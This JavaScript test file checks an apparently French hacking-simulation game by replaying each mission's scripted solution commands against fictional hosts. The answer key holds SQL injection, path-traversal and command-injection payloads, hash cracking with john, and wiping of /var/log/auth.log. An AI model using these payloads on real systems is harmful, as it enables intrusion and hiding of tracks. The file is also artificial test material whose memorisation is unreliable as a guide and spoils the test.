import { Game } from '../src/engine/game.js';
import { MISSIONS, missionById } from '../src/levels/index.js';

const SOL = {
  a1m1: ['ls -la', 'cat .veille/adieu.txt', 'cat /var/log/auth.log', 'grep 03:12 /var/log/auth.log', 'grep relais /etc/passwd', 'valider corbeau'],
  a1m2: ['exiftool contact.jpg', 'valider cotonou', 'valider sanctuaire'],
  a1m3: ['chmod 600 .ssh/id_ed25519', 'find / -perm -4000 -type f', 'rm /opt/.cache/revshell', 'echo SANCTUAIRE > VEROUILLE'],
  a2m1: ['cat /etc/hosts', 'nmap -sV 10.66.0.40', 'valider 10.66.0.40', 'valider ssh'],
  a2m2: ['cat loot/hashes.txt', 'john --wordlist=/usr/share/wordlists/noms.txt loot/hashes.txt', 'john --show loot/hashes.txt', 'ssh -p lune2019 relais@10.66.0.40'],
  a2m3: ['sudo -l', 'find / -perm -4000 -type f 2>/dev/null', 'vigile', 'cat /srv/reliquaire/dossier-mara.txt'],
  a3m1: ['curl http://reliquaire/', `curl -d "user=admin&pass=' OR '1'='1" http://reliquaire/login`, `curl "http://reliquaire/search?q=x' UNION SELECT user,pass FROM comptes-- "`, 'valider cl3_du_sanctuaire'],
  a3m2: ['curl "http://reliquaire/lire?doc=rapport.txt"', 'curl "http://reliquaire/lire?doc=../../../../etc/passwd"', 'curl "http://reliquaire/lire?doc=../../../srv/reliquaire/conf/db.conf"', 'valider sanctum'],
  a3m3: ['curl "http://reliquaire/diag?host=10.66.0.1"', 'curl "http://reliquaire/diag?host=x;whoami"', 'curl "http://reliquaire/diag?host=x;cat /srv/gardien/sanctuaire.key"', 'valider nyx-7a4e-sanctum'],
  a4m1: ['ps aux', 'grep beacon /tmp/.x/exfil.log', 'cat /var/spool/cron/crontabs/www-data', 'valider 46.21.0.66'],
  a4m2: ['iptables -A INPUT -s 46.21.0.66 -j DROP', 'rm /var/spool/cron/crontabs/www-data', 'kill 1337', 'rm -rf /tmp/.x', 'scan'],
  a5m1: ['ssh -p NYX-7A4E-SANCTUM gardien@sanctuaire', 'cat /srv/sanctum/preuve-corbeau.txt', 'valider cendres-01'],
  a5m2: ['mkdir -p ~/butin', 'cp /srv/sanctum/preuve-corbeau.txt ~/butin/preuve.txt && sha256sum ~/butin/preuve.txt > ~/butin/preuve.sha256', 'iptables -A INPUT -s 10.8.0.6 -j DROP && kill 6606', ": > /var/log/auth.log"],
};

let allPass = true;
for (const m of MISSIONS) {
  const cmds = SOL[m.id];
  if (!cmds) { console.log(`[${m.id}] PAS DE SOLUTION`); allPass = false; continue; }
  let failed = false;
  const g = new Game(m, { onEvent: (e) => { if (e.type === 'fail') failed = e.kind; } });
  for (const c of cmds) { g.exec(c); if (g.state.finished) break; }
  const p = g.evaluate();
  const done = p.done === p.total && !g.state.failed;
  if (!done) {
    allPass = false;
    console.log(`[${m.id}] ❌ ${p.done}/${p.total}  trace=${g.state.trace}  fail=${g.state.failed || '-'}`);
    for (const o of m.objectives) if (!g.state.done[o.id]) console.log(`      manquant: ${o.id} — ${o.label}`);
  } else {
    console.log(`[${m.id}] ✅ ${p.done}/${p.total}  trace=${g.state.trace}  "${m.title}"`);
  }
}
console.log(allPass ? '\n=== TOUTES LES MISSIONS SONT JOUABLES ===' : '\n=== DES MISSIONS ÉCHOUENT ===');
process.exit(allPass ? 0 : 1);
